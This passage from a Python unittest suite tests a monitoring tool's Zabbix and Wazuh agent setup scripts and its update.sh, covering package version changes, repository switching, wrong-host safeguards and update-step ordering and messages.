        self.assertNotIn("downgrade", calls)                    # dnf downgrade to a newer one changes nothing

    def test_an_older_version_is_a_downgrade(self):
        r, calls = self.rpm_agent(installed="8.0.2")
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertIn("downgrade -y -q --disableexcludes=zabbix zabbix-agent2-8.0.1", calls)

    def test_zabbix_s_repository_of_another_series_is_moved_to_this_one_first(self):
        # the 7.0 repository has no 8.0 agent
        r, calls = self.rpm_agent(installed="7.0.5", release="7.0")
        self.assertEqual(r.returncode, 0, r.stderr)
        # the release package of that series, downloaded and checked first (tests/test_agent_repositories.py)
        self.assertIn("curl https://repo.zabbix.com/zabbix/8.0/release/rhel/9/noarch/zabbix-release-latest-8.0.el9.noarch.rpm", calls)
        self.assertRegex(calls, r"rpm -Uvh --oldpackage \S+/release\.rpm\n")
        self.assertLess(calls.index("-Uvh"), calls.index("dnf install"))
        r, calls = self.rpm_agent(installed="8.0.1")
        self.assertNotIn("-Uvh", calls)                                     # the right one, nothing to do

    def test_the_repository_file_kiz_changed_is_replaced_by_the_new_series_one(self):
        # kiz's exclude made zabbix.repo "changed": rpm keeps it (7.0) and puts 8.0's beside it as .rpmnew
        repo = self.d / "zabbix.repo"
        repo.write_text("[zabbix]\nbaseurl=7.0\nexclude=zabbix-agent2\n")
        r, calls = self.rpm_agent(installed="7.0.5", release="7.0")
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertEqual(repo.read_text(), "[zabbix]\nbaseurl=8.0\nexclude=zabbix-agent2\n")   # kiz's exclude at once
        self.assertFalse((self.d / "zabbix.repo.rpmnew").exists())
        # the file it replaced may hold the user's own settings (a mirror, a proxy): kept, and said
        self.assertEqual((self.d / "zabbix.repo.kiz-old").read_text(), "[zabbix]\nbaseurl=7.0\nexclude=zabbix-agent2\n")
        self.assertIn(f"{repo}.kiz-old", r.stdout + r.stderr)

    def test_a_failed_install_after_the_series_switch_leaves_kiz_s_exclude_in_place(self):
        # else dnf upgrade would take the agent past kiz server's Zabbix
        repo = self.d / "zabbix.repo"
        repo.write_text("[zabbix]\nbaseurl=7.0\nexclude=zabbix-agent2\n")
        r, calls = self.rpm_agent(installed="7.0.5", release="7.0", moves=False, fails=True)
        self.assertNotEqual(r.returncode, 0)
        self.assertIn("exclude=zabbix-agent2", repo.read_text())

    def test_a_newer_series_repository_is_moved_back_to_kiz_s(self):
        r, calls = self.rpm_agent(installed="8.2.0", release="8.2")
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertIn("--oldpackage", calls)

    def test_a_package_command_that_fails_says_what_to_check(self):
        r, calls = self.rpm_agent(installed="", moves=False, fails=True)
        self.assertNotEqual(r.returncode, 0)
        self.assertIn("zabbix-agent2 is not installed, not 8.0.1", r.stderr)
        self.assertIn("reachable from here", r.stderr)

    def test_a_package_command_that_changed_nothing_stops_the_setup(self):
        r, calls = self.rpm_agent(installed="8.0.0", moves=False)
        self.assertNotEqual(r.returncode, 0)
        self.assertIn("zabbix-agent2 is 8.0.0, not 8.0.1", r.stderr)

    def test_an_agent_that_reports_to_another_zabbix_is_not_taken_over(self):
        # the company's monitoring would stop without a word
        self.main.write_text(self.MAIN.replace("ServerActive=127.0.0.1", "ServerActive=zabbix.example.com"))
        r = self.fn(f'kiz_zabbix_other "{self.main}" "{self.d}/zabbix_agent2.d" 10.0.0.5')
        self.assertEqual(r.stdout.strip(), "zabbix.example.com")
        self.main.write_text(self.MAIN)                                     # the package's own defaults
        self.assertEqual(self.fn(f'kiz_zabbix_other "{self.main}" "{self.d}/zabbix_agent2.d" 10.0.0.5').stdout, "")
        self.assertEqual(self.conf().returncode, 0)                         # kiz's own settings
        self.assertEqual(self.fn(f'kiz_zabbix_other "{self.main}" "{self.d}/zabbix_agent2.d" 10.0.0.5').stdout, "")
        # kiz's own settings may point elsewhere: re-pointing at a new kiz server address is no take-over
        self.assertEqual(self.fn(f'kiz_zabbix_other "{self.main}" "{self.d}/zabbix_agent2.d" 10.0.0.9').stdout, "")

    def test_settings_written_with_spaces_around_the_equals_sign_count_too(self):
        # the agent reads "ServerActive = x" as ServerActive=x (CodeRabbit, PR #2)
        self.main.write_text(self.MAIN.replace("ServerActive=127.0.0.1", " ServerActive = zabbix.example.com"))
        r = self.fn(f'kiz_zabbix_other "{self.main}" "{self.d}/zabbix_agent2.d" 10.0.0.5')
        self.assertEqual(r.stdout.strip(), "zabbix.example.com")
        self.main.write_text(self.MAIN.replace("ServerActive=127.0.0.1", "ServerActive = 127.0.0.1")
                             .replace("Hostname=Zabbix server", "Hostname =Zabbix server"))
        self.assertEqual(self.conf().returncode, 0)
        text = self.main.read_text()
        self.assertIn("# kiz.conf sets this: ServerActive = 127.0.0.1", text)   # not set twice
        self.assertIn("# kiz.conf sets this: Hostname =Zabbix server", text)

    def test_the_machine_key_and_names_are_checked_before_anything_is_installed(self):
        # a forgotten key left the package's defaults: an open port 10050 and "Zabbix server";
        # the line run on this PC instead of the target installed the agent here (2026-11-14)
        main = main_lines(REPO / "scripts" / "zabbix-agent-setup.sh")
        for step in ("kiz_zabbix_preflight /etc/zabbix/zabbix_agent2.conf", "key=\"$(kiz_zabbix_ask_key /etc/zabbix/kiz.psk \"$ZABBIX_HOSTNAME\")\""):
            for install in ('kiz_zabbix_apt_agent "$ZABBIX_VERSION"', 'kiz_zabbix_rpm_agent "$pm"'):
                self.assertLess(main.index(step), main.index(install), step)
        self.assertLess(main.index("PATH=/usr/sbin:/usr/bin:/sbin:/bin"), main.index("kiz_zabbix_preflight"))
        for server, name in (("10.0.0.5", "ec2-user@host"), ("10.0.0.5\nx", "app01")):
            self.assertNotEqual(self.fn(f'kiz_zabbix_names "{server}" "{name}"').returncode, 0, name)
        self.assertEqual(self.fn('kiz_zabbix_names 10.0.0.5 app01').returncode, 0)

    def test_a_line_run_on_another_machine_stops_and_says_where_it_belongs(self):
        import socket
        here = subprocess.run(["bash", "-c", "hostname -f 2>/dev/null || hostname"], capture_output=True, text=True).stdout.strip()
        self.assertEqual(self.fn(f'kiz_on_target "{here}" app01').returncode, 0)
        r = self.fn('kiz_on_target ip-10-0-0-7 worker01')
        self.assertNotEqual(r.returncode, 0)
        self.assertIn("worker01 (host name ip-10-0-0-7)", r.stderr)
        self.assertIn(f"this machine is {here}", r.stderr)
        self.assertIn("ssh worker01", r.stderr)
        # no host name from the scan: the line cannot tell the target from this PC, so it stops
        r = self.fn('kiz_on_target "" worker01')
        self.assertNotEqual(r.returncode, 0)
        self.assertIn("./kiz scan worker01", r.stderr)

    def test_a_machine_whose_full_name_is_localhost_is_known_by_its_short_name(self):
        # /etc/hosts "127.0.0.1 localhost app01": hostname -f says localhost even after hostnamectl
        bin_ = self.d / "hn2"
        bin_.mkdir()
        (bin_ / "hostname").write_text('#!/usr/bin/env bash\n[[ "${1:-}" == -f ]] && { echo localhost; exit 0; }\necho app01\n')
        (bin_ / "hostname").chmod(0o755)
        run = lambda want: subprocess.run(["bash", "-c", f'source "$1"; kiz_on_target {want} app01', "-",
                                           str(REPO / "scripts" / "zabbix-agent-setup.sh")], capture_output=True,
                                          text=True, env={"PATH": f"{bin_}:{os.environ['PATH']}"}, timeout=30)
        self.assertEqual(run("app01").returncode, 0)
        for want in ("localhost", "localhost.localdomain", "localhost6.localdomain6"):   # an old line: every machine
            r = run(want)
            self.assertNotEqual(r.returncode, 0, want)
            self.assertIn("./kiz scan app01", r.stderr)

    def test_the_host_name_is_compared_whole(self):
        # short and full names of one machine match; a longer name with the same start is another machine
        bin_ = self.d / "hn"
        bin_.mkdir()
        # two full names are compared whole: app01 of another domain is another machine (CodeRabbit, PR #2).
        # Host names do not tell upper from lower case.
        cases = (("app01.example", "app01", True), ("app01", "app01.example", True),
                 ("app01.example", "app01.example", True), ("app011", "app01", False),
                 ("app01", "app011.example", False), ("web01.example", "app01.example", False),
                 ("app01.a.example", "app01.b.example", False), ("APP01.Example", "app01.example", True),
                 ("App01", "app01", True))
        for script in ("zabbix-agent-setup.sh", "wazuh-agent-setup.sh"):
            for here, want, same in cases:
                with self.subTest(script=script, here=here, want=want):
                    (bin_ / "hostname").write_text(f"#!/usr/bin/env bash\necho {here}\n")
                    (bin_ / "hostname").chmod(0o755)
                    r = subprocess.run(["bash", "-c", f'source "$1"; kiz_on_target {want} app01', "-",
                                        str(REPO / "scripts" / script)], capture_output=True, text=True,
                                       env={"PATH": f"{bin_}:{os.environ['PATH']}"}, timeout=30)
                    self.assertEqual(r.returncode == 0, same, r.stderr)

    def test_a_machine_with_no_name_is_not_the_machine_the_line_is_for(self):
        # hostname printing nothing gave "" here; ".x" in the line has the short name "" too, so the line went on
        # (found by fuzz/fuzz_crowdsec_target_name.py, 2026-12-19). The scan never gives such a name, but the line
        # is the last check before root changes the machine.
        bin_ = self.d / "hn-none"
        bin_.mkdir()
        (bin_ / "hostname").write_text("#!/usr/bin/env bash\nexit 0\n")
        (bin_ / "hostname").chmod(0o755)
        for script in ("zabbix-agent-setup.sh", "wazuh-agent-setup.sh", "otel-agent-setup.sh", "falco-agent-setup.sh",
                       "crowdsec-agent-setup.sh"):
            for want in (".x", ".", "app01"):
                with self.subTest(script=script, want=want):
                    r = subprocess.run(["bash", "-c", f'source "$1"; kiz_on_target "{want}" app01', "-",
                                        str(REPO / "scripts" / script)], capture_output=True, text=True,
                                       env={"PATH": f"{bin_}:{os.environ['PATH']}"}, timeout=30)
                    self.assertNotEqual(r.returncode, 0, r.stderr)
                    self.assertIn("nothing was changed here", r.stderr)

    def preflight(self, target, **env):
        return subprocess.run(["bash", "-c", f'source "$1"; kiz_zabbix_preflight "{self.main}" "{self.d}/zabbix_agent2.d"',
                               "-", str(REPO / "scripts" / "zabbix-agent-setup.sh")], capture_output=True, text=True,
                              env={"PATH": os.environ["PATH"], "ZABBIX_SERVER": "10.0.0.5", "ZABBIX_HOSTNAME": "app01",
                                   "KIZ_TARGET_HOSTNAME": target, **env}, timeout=30)

    def test_the_agent_must_read_kiz_s_folder_and_no_folder_kiz_does_not_check(self):
        # without the Include kiz.conf is never read: the agent would run on the package's defaults (port 10050
        # open, "Zabbix server"); an Include elsewhere could hold another Zabbix kiz did not see (CodeRabbit, PR #2)
        here = subprocess.run(["bash", "-c", "hostname -f 2>/dev/null || hostname"], capture_output=True, text=True).stdout.strip()
        folder = self.d / "zabbix_agent2.d"
        self.main.write_text(self.MAIN.replace(f"Include={folder}/*.conf\n", ""))
        for r in (self.preflight(here), self.preflight(here, ZABBIX_TAKE_OVER="1"), self.conf()):
            self.assertNotEqual(r.returncode, 0)
            self.assertIn(f"Include={folder}/*.conf", r.stderr)                 # the line to add
            self.assertIn(str(self.main), r.stderr)
        self.assertFalse((folder / "kiz.conf").exists())
        self.main.write_text(self.MAIN + "Include=/opt/other/zabbix/*.conf\n")
        r = self.preflight(here)
        self.assertNotEqual(r.returncode, 0)
        self.assertIn("/opt/other/zabbix/*.conf", r.stderr)
        self.main.write_text(self.MAIN)
        self.assertEqual(self.preflight(here).returncode, 0)
        self.assertEqual(self.conf().returncode, 0)

    def test_a_folder_inside_kiz_s_that_kiz_does_not_read_is_refused(self):
        # kiz looks for another Zabbix server in *.conf and the package's plugins.d/*.conf only (review 2026-11-15)
        here = subprocess.run(["bash", "-c", "hostname -f 2>/dev/null || hostname"], capture_output=True, text=True).stdout.strip()
        folder = self.d / "zabbix_agent2.d"
        for extra in (f"Include={folder}/other/*.conf", f"Include={folder}", f"Include={folder}/*"):
            with self.subTest(extra=extra):
                self.main.write_text(self.MAIN + extra + "\n")
                r = self.preflight(here)
                self.assertNotEqual(r.returncode, 0)
                self.assertIn(extra.split("=", 1)[1], r.stderr)
        (folder / "plugins.d").mkdir()
        (folder / "plugins.d" / "x.conf").write_text("ServerActive=zabbix.example.com\n")
        self.main.write_text(self.MAIN)
        r = self.preflight(here)
        self.assertNotEqual(r.returncode, 0)                       # another Zabbix, in plugins.d
        self.assertIn("zabbix.example.com", r.stderr)

    def test_preflight_runs_every_check(self):
        here = subprocess.run(["bash", "-c", "hostname -f 2>/dev/null || hostname"], capture_output=True, text=True).stdout.strip()
        self.assertEqual(self.preflight(here).returncode, 0)
        self.assertIn("this machine is", self.preflight("elsewhere01").stderr)              # another machine
        self.assertNotEqual(self.preflight("").returncode, 0)                                 # no host name
        self.assertIn("Zabbix cannot take", subprocess.run(
            ["bash", "-c", f'source "$1"; kiz_zabbix_preflight "{self.main}" "{self.d}/zabbix_agent2.d"', "-",
             str(REPO / "scripts" / "zabbix-agent-setup.sh")], capture_output=True, text=True, timeout=30,
            env={"PATH": os.environ["PATH"], "ZABBIX_SERVER": "10.0.0.5", "ZABBIX_HOSTNAME": "u@h",
                 "KIZ_TARGET_HOSTNAME": here}).stderr)
        self.main.write_text(self.MAIN.replace("ServerActive=127.0.0.1", "ServerActive=zabbix.example.com"))
        r = self.preflight(here)
        self.assertNotEqual(r.returncode, 0)                                                  # another Zabbix's agent
        self.assertIn("ZABBIX_TAKE_OVER=1", r.stderr)
        self.assertEqual(self.preflight(here, ZABBIX_TAKE_OVER="1").returncode, 0)


class WazuhAgentSetupOnTargetTest(unittest.TestCase):
    def test_the_wazuh_line_stops_on_another_machine_too(self):
        main = main_lines(REPO / "scripts" / "wazuh-agent-setup.sh")
        # kiz server's own line (manager 127.0.0.1) has no host name to check; every target's line does
        # (not the address: a target reached over an ssh tunnel gets 127.0.0.1 too)
        self.assertIn('if [[ "$WAZUH_AGENT_NAME" != kiz-server || -z "${KIZ_WATCH:-}" ]]; then kiz_on_target "${KIZ_TARGET_HOSTNAME:-}" "$WAZUH_AGENT_NAME"; fi', main)
        self.assertLess(main.index("kiz_on_target"), main.index('kiz_wazuh_setup "" "$keyline"'))   # installs
        self.assertLess(main.index("PATH=/usr/sbin:/usr/bin:/sbin:/bin"), main.index("kiz_on_target"))
        r = subprocess.run(["bash", "-c", 'source "$1"; kiz_on_target ip-10-0-0-7 worker01', "-",
                            str(REPO / "scripts" / "wazuh-agent-setup.sh")], capture_output=True, text=True, timeout=30)
        self.assertNotEqual(r.returncode, 0)
        self.assertIn("ssh worker01", r.stderr)


# the user's rule files that use kiz's rule IDs (compose/wazuh-manager/kiz_rules.xml), as update.sh asks the manager
UPDATE_RULES_TAKEN = ("grep -lE 'id[[:space:]]*=[[:space:]]*[^0-9](10050[01]|10051[0-8]|100520)[^0-9]' /var/ossec/etc/rules/*.xml | grep -vx "
                      "/var/ossec/etc/rules/kiz_rules.xml || true")


# whether kiz's filter is in the manager's Filebeat settings: grep's own answer, printed (docker exec says a stopped
# manager with exit 1 too)
UPDATE_FILEBEAT_CHECK = ("grep -qF \"kiz: the kiz agent's lines stay out of the indexer\" /etc/filebeat/filebeat.yml; "
                         "echo kiz-grep=$?")


UPDATE_CA_HEALTH = "exec -T step-ca step ca health --ca-url https://localhost:9000 --root /home/step/certs/root_ca.crt"


class UpdateScriptTest(unittest.TestCase):
    """scripts/update.sh: new code (git), rebuild, check, start, apply — no questions, no sudo, no test message."""

    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory()
        self.addCleanup(self.tmp.cleanup)
        self.root = Path(self.tmp.name) / "kiz"
        (self.root / "scripts").mkdir(parents=True)
        shutil.copy(REPO / "scripts" / "update.sh", self.root / "scripts" / "update.sh")
        copy_ui_lib(self.root)
        # ./kiz records how update.sh calls it
        # (KIZ_FAIL=<first word>: that call fails, e.g. KIZ_FAIL=core for the bootstrap)
        # (FILEBEAT=missing: kiz's filter is not in Filebeat's settings; RULES_TAKEN: the user's rule files with kiz's
        # rule IDs; NO_REPORT=1: kiz server's own kiz agent has not reported)
        (self.root / "kiz").write_text('#!/usr/bin/env bash\necho "$*" >> "$(dirname "$0")/calls.log"\n'
                                       '[[ "$*" != "core bootstrap" ]] || echo \'{"mediatypes": []}\'\n'
                                       '[[ "$*" == "core outdated-agents"* && "${KIZ_FAIL:-}" == core-outdated ]] && exit 1\n'
                                       '[[ "$*" == *filebeat.yml* ]] && { f="${FILEBEAT:-0}"; [[ "$f" == down ]] && exit 1; echo "kiz-grep=$f"; exit 0; }\n'
                                       '[[ "$*" == *kiz_rules.xml* ]] && { printf "%b" "${RULES_TAKEN:-}"; exit 0; }\n'
                                       '[[ "$*" == "core kiz-agent-reported"* ]] && { r="${NO_REPORT:-ok}"; [[ "$r" == down ]] && exit 1; echo "kiz-reported=$r"; exit 0; }\n'
                                       '[[ "$*" == *"step-ca step ca health"* && -n "${CA_DOWN:-}" ]] && exit 1\n'
                                       '[[ "$1" != "${KIZ_FAIL:-}" ]]\n')
        (self.root / "kiz").chmod(0o755)
        # how to open the dashboard: tested in AccessHintTest, here a stand-in
        (self.root / "scripts" / "access-hint.sh").write_text('#!/usr/bin/env bash\necho "  Open ACCESS-HINT"\n')
        (self.root / "scripts" / "access-hint.sh").chmod(0o755)
        # Wazuh's passwords: tested in test_wazuh_passwords.py
        (self.root / "scripts" / "install-wazuh-passwords.sh").write_text(
            '#!/usr/bin/env bash\necho "wazuh-passwords $*" >> "$(dirname "$0")/../calls.log"\n')
        (self.root / "scripts" / "install-wazuh-passwords.sh").chmod(0o755)
        # the Zabbix agents' key: tested in AgentKeyScriptTest
        # (prune wazuh: the clean-up of the Wazuh registrations kiz did not key, tested in AgentKeyPruneTest;
        # PRUNE_FAIL=1: it did not finish; with --dry-run it prints $PRUNE_DRY, what it would remove)
        (self.root / "scripts" / "agent-key.sh").write_text(
            '#!/usr/bin/env bash\necho "agent-key $*" >> "$(dirname "$0")/../calls.log"\n'
            '[[ "$1" == prune ]] || exit 0\n'
            '[[ "${3:-}" == --dry-run ]] && { printf "%b" "${PRUNE_DRY:-}"; [[ -z "${PRUNE_DRY_FAIL:-}" ]]; exit; }\n'
            '[[ -z "${PRUNE_FAIL:-}" ]]\n')
        (self.root / "scripts" / "agent-key.sh").chmod(0o755)
        # kiz server's own line: the real one (it needs the version from versions.env)
        shutil.copy(REPO / "scripts" / "install-host-agent.sh", self.root / "scripts" / "install-host-agent.sh")
        # how long Wazuh's alerts stay searchable: tested in test_wazuh_retention.py
        (self.root / "scripts" / "update-wazuh-retention.sh").write_text(
            '#!/usr/bin/env bash\necho "wazuh-retention" >> "$(dirname "$0")/../calls.log"\n')
        (self.root / "scripts" / "update-wazuh-retention.sh").chmod(0o755)
        # the images no longer pinned: tested in OldImagesTest
        (self.root / "scripts" / "update-old-images.sh").write_text(
            '#!/usr/bin/env bash\necho "old-images" >> "$(dirname "$0")/../calls.log"\n')
        (self.root / "scripts" / "update-old-images.sh").chmod(0o755)
        # the prerequisite check records that it ran (PREFLIGHT=fail: something is missing)
        (self.root / "scripts" / "preflight.sh").write_text(
            '#!/usr/bin/env bash\necho "preflight $*" >> "$(dirname "$0")/../calls.log"\n[[ "$PREFLIGHT" != fail ]]\n')
        (self.root / "scripts" / "preflight.sh").chmod(0o755)
        (self.root / "versions.env").write_text("WAZUH_VERSION=4.14.9\n" + ScanHostSaysWhatItCannotCheckTest.BETTERLEAKS)
        (self.root / ".env").write_text("")
        vendor = self.root / "vendor" / "wazuh-docker"
        vendor.mkdir(parents=True)
        (vendor / ".kiz-version").write_text("4.14.9\n")
        self.git = ["git", "-c", "user.name=t", "-c", "user.email=t@example.com"]

    def run_update(self):
        return subprocess.run([str(self.root / "scripts" / "update.sh")], capture_output=True, text=True,
                              cwd=tempfile.gettempdir(), timeout=60)

    def calls(self):
        f = self.root / "calls.log"
        return f.read_text().splitlines() if f.exists() else []

    def test_a_ca_that_does_not_answer_after_the_update_is_said_with_where_to_look(self):
        r = subprocess.run([str(self.root / "scripts" / "update.sh")], capture_output=True, text=True,
                           cwd=tempfile.gettempdir(), timeout=60,
                           env={**os.environ, "CA_DOWN": "1", "KIZ_CA_WAIT_SECONDS": "0"})
        self.assertIn("kiz's CA", r.stderr)
        self.assertIn("./kiz logs step-ca", r.stderr)
        self.assertIn("core bootstrap", self.calls())   # the rest of the update still runs

    def test_rebuilds_checks_starts_and_applies_in_order(self):
        r = self.run_update()
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertEqual(self.calls(), ["preflight update",
                                        "wazuh-passwords env",            # before anything reads the compose files
                                        "agent-key env",                  # the bootstrap requires the agents' key
                                        # every step again, also where compose's bake reads no build.no_cache
                                        "build --no-cache kiz-core", "run --rm --no-deps kiz-core check-config",
                                        "wazuh-passwords apply",          # the indexer first, then the rest with them
                                        "up -d --remove-orphans",
                                        # its script is a bind mount compose does not compare: a new one is read
                                        "restart kiz-agent-scan",
                                        # the same for the new monitoring's rules and settings (a new file is read)
                                        "restart vmalert alertmanager kiz-collector step-ca",
                                        # kiz's CA answers again (a wrong password in .env stops it)
                                        UPDATE_CA_HEALTH,
                                        "wazuh-passwords screen",         # a changed API password reaches the screen
                                        "old-images",                     # once the new ones run
                                        "wazuh-retention", "core bootstrap",
                                        # the agents older than kiz server's (each is upgraded on its server)
                                        "exec -T wazuh.manager /var/ossec/bin/agent_upgrade -l",
                                        "core outdated-agents",
                                        # once the manager runs with enrollment closed: the registrations from before
                                        "agent-key prune wazuh",
                                        # the kiz agents' lines: out of the indexer, kiz's rule IDs not the user's
                                        "exec -T wazuh.manager sh -c " + UPDATE_FILEBEAT_CHECK,
                                        "exec -T wazuh.manager sh -c " + UPDATE_RULES_TAKEN,
                                        # kiz server's own kiz agent
                                        "exec -T wazuh.manager /var/ossec/bin/agent_control -l",
                                        "core kiz-agent-reported kiz-server"])

    def update_with(self, **env):
        return subprocess.run([str(self.root / "scripts" / "update.sh")], capture_output=True, text=True,
                              cwd=tempfile.gettempdir(), timeout=60, env={**os.environ, **env})

    def test_kiz_servers_own_wazuh_agent_without_the_kiz_agent_gets_its_line(self):
        # kiz-server is connected (B1/B2) but its line from before had no kiz agent
        r = self.update_with(NO_REPORT="never")
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertIn("kiz server's own kiz agent has not reported", r.stderr)
        line = "./kiz agent-key --print wazuh kiz-server | sudo env WAZUH_VERSION=4.14.9 WAZUH_MANAGER=127.0.0.1"
        self.assertIn(line, r.stderr)
        self.assertNotIn("WAZUH_VERSION is not set", r.stderr)
        self.assertNotIn(line, self.run_update().stderr)
        self.assertNotIn(line, self.update_with(NO_REPORT="unknown").stderr)   # not known: no line
        self.assertNotIn(line, self.update_with(NO_REPORT="down").stderr)      # kiz-core not running: no line
        r = self.update_with(NO_REPORT="stale:30")                             # reported once, not for 30 hours
        self.assertIn("kiz server's own kiz agent has not reported for 30 hours", r.stderr)
        self.assertIn(line, r.stderr)
        self.assertNotIn("not reported yet", r.stderr)


    def test_kiz_servers_own_kiz_agent_that_could_not_look_is_said(self):
        r = self.update_with(NO_REPORT="cannot:no_scanner")
        self.assertIn("kiz server's own kiz agent could not look for secret values: Betterleaks is not installed", r.stderr)
        self.assertIn("KIZ_AGENT_GZ=", r.stderr)
        r = self.update_with(NO_REPORT="cannot:no_isolation")
        self.assertIn("kiz server's own kiz agent could not look for secret values: this server cannot run Betterleaks", r.stderr)
        self.assertNotIn("sudo env", r.stderr)

    def test_kiz_servers_own_kiz_agent_with_an_older_list_of_files_to_skip_gets_its_line(self):
        r = self.update_with(NO_REPORT="skip")
        self.assertIn("kiz server's own kiz agent uses an older list of files to skip (config/kiz.toml [secrets] skip)", r.stderr)
        self.assertIn("KIZ_AGENT_GZ=", r.stderr)

    def test_kiz_servers_own_version_1_kiz_agent_gets_its_line(self):
        r = self.update_with(NO_REPORT="older")
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertIn("kiz server's own kiz agent is an older version that does not send whether the server needs a "
                      "restart, nor its containers", r.stderr)
        self.assertIn("KIZ_AGENT_GZ=", r.stderr)

    def test_kiz_servers_own_agents_set_up_by_an_older_kiz_get_their_line(self):
        r = self.update_with(NO_REPORT="settings")
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertIn("kiz server's own kiz agent was set up by an older kiz, without this one's security settings", r.stderr)
        self.assertIn("KIZ_AGENT_GZ=", r.stderr)

    def test_kiz_servers_own_version_2_kiz_agent_gets_its_line(self):
        r = self.update_with(NO_REPORT="nofiles")
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertIn("kiz server's own kiz agent is an older version whose apps' lock files kiz server does not check",
                      r.stderr)
        self.assertIn("KIZ_AGENT_GZ=", r.stderr)

    def test_kiz_servers_own_old_kiz_agent_gets_its_line(self):
        r = self.update_with(NO_REPORT="old")
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertIn("kiz server's own kiz agent is an older version that does not look for secret values", r.stderr)
        self.assertIn("./kiz agent-key --print wazuh kiz-server | sudo env WAZUH_VERSION=4.14.9 WAZUH_MANAGER=127.0.0.1", r.stderr)
        for var in ("KIZ_AGENT_GZ=", "BETTERLEAKS_SHA256_LINUX_X64=" + "a" * 64, "BETTERLEAKS_SHA256_LINUX_ARM64=" + "b" * 64):
            self.assertIn(var, r.stderr)
        (self.root / "versions.env").write_text("WAZUH_VERSION=4.14.9\nBETTERLEAKS_VERSION=1.9.0\n")
        r = self.update_with(NO_REPORT="old")
        self.assertIn("kiz could not make the line that adds it", r.stderr)
        self.assertNotIn("sudo env", r.stderr)

    def test_a_filebeat_without_kizs_filter_is_said_and_the_update_still_ends(self):
        r = self.update_with(FILEBEAT="1")
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertIn("the kiz agents' lines reach Wazuh's search database", r.stderr)
        self.assertIn("kiz is up to date.", r.stdout)
        self.assertNotIn("search database", self.run_update().stderr)
        # the manager could not be asked: not "missing"
        r = self.update_with(FILEBEAT="down")
        self.assertNotIn("search database", r.stderr)
        self.assertIn("could not check whether kiz's filter is in the Filebeat settings", r.stderr)

    def test_the_rule_id_check_reads_every_form_wazuh_takes(self):
        # Wazuh takes spaces around = and an opening tag over several lines (its XML reader)
        pattern = UPDATE_RULES_TAKEN.split("'")[1]
        with tempfile.TemporaryDirectory() as d:
            forms = {"plain": '<rule id="100500" level="3">', "single": "<rule id='100501' level='3'>",
                     "spaces": '<rule id = "100500" level="3">', "lines": '<rule level="3"\n      id="100501">',
                     "falco": '<rule id="100510" level="10">', "package": '<rule id="100518" level="3">',
                     "other4": '<rule id="100519" level="3">', "crowdsec": '<rule id="100520" level="10">',
                     "other": '<rule id="100502" level="3">', "other3": '<rule id="1005200" level="3">',
                     "other2": '<rule id="1005100" level="3">', "if_sid": "<if_sid>100500</if_sid>"}
            for name, text in forms.items():
                (Path(d) / f"{name}.xml").write_text(text + "\n")
            r = subprocess.run(["grep", "-lE", pattern, *sorted(str(x) for x in Path(d).iterdir())],
                               capture_output=True, text=True)
            self.assertEqual(sorted(Path(x).stem for x in r.stdout.split()),
                             ["crowdsec", "falco", "lines", "package", "plain", "single", "spaces"])

    def test_the_users_rules_with_kizs_rule_ids_are_named(self):
        # Wazuh keeps the first rule of an ID it reads and warns (seen on the dev EC2's manager, 2026-11-16)
        r = self.update_with(RULES_TAKEN="/var/ossec/etc/rules/local_rules.xml\n")
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertIn("/var/ossec/etc/rules/local_rules.xml", r.stderr)
        self.assertIn("100500, 100501, 100510 to 100518 or 100520", r.stderr)

    def test_a_clean_up_that_did_not_finish_says_so_and_the_update_still_ends(self):
        r = subprocess.run([str(self.root / "scripts" / "update.sh")], capture_output=True, text=True,
                           cwd=tempfile.gettempdir(), timeout=60, env={**os.environ, "PRUNE_FAIL": "1"})
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertIn("kiz did not finish removing the Wazuh registrations it did not key", r.stderr)
        self.assertIn("      ./kiz update\n", r.stderr)
        self.assertIn("kiz is up to date.", r.stdout)

    def test_when_wazuh_cannot_say_which_agents_are_older_it_says_so_and_what_to_check(self):
        # agent_upgrade prints its errors on stdout and exits 0: kiz-core says it is no list
        r = subprocess.run([str(self.root / "scripts" / "update.sh")], capture_output=True, text=True,
                           cwd=tempfile.gettempdir(), timeout=60,
                           env={**os.environ, "KIZ_FAIL": "core-outdated", "KIZ_WAIT_SECONDS": "0"})
        self.assertEqual(r.returncode, 0, r.stderr)                    # kiz itself is up to date
        self.assertIn("could not ask kiz server's Wazuh which agents run another version", r.stderr)
        self.assertIn("      ./kiz status\n", r.stderr)
        self.assertIn("kiz is up to date.", r.stdout)                   # the rest of the update still ends well

    def test_says_where_to_look_once_it_is_done(self):
        r = self.run_update()
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertIn("ACCESS-HINT", r.stdout)                # the URL, and how to reach it from this PC
        last = r.stdout[r.stdout.index("applying the config to Zabbix"):].splitlines()[1:]
        self.assertEqual([l.strip() for l in last if l.strip()], ["kiz is up to date.", "Open ACCESS-HINT"])

    def test_says_nothing_obvious(self):
        # what every run would say the same way: the result of the bootstrap (JSON), "done" before
        # "kiz is up to date.", a heading for steps that print their own line
        r = self.run_update()
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertNotIn("mediatypes", r.stdout)
        self.assertNotIn("==> done", r.stdout)
        self.assertNotIn("Wazuh passwords in .env", r.stdout)
        self.assertNotIn("keeping Wazuh alerts", r.stdout)

    def test_a_failure_in_a_quiet_step_still_says_where_it_stopped(self):
        (self.root / "scripts" / "update-wazuh-retention.sh").write_text("#!/usr/bin/env bash\nexit 1\n")
        r = self.run_update()
        self.assertNotEqual(r.returncode, 0)
        self.assertIn("kiz update stopped at: keeping Wazuh alerts searchable", r.stderr)

    def test_a_failed_step_says_what_to_run_again_and_no_url(self):
        r = subprocess.run([str(self.root / "scripts" / "update.sh")], capture_output=True, text=True,
                           cwd=tempfile.gettempdir(), timeout=60, env={**os.environ, "KIZ_FAIL": "core"})
        self.assertNotEqual(r.returncode, 0)
        self.assertIn("kiz update stopped", r.stderr)
        self.assertIn("applying the config to Zabbix", r.stderr)   # where it stopped
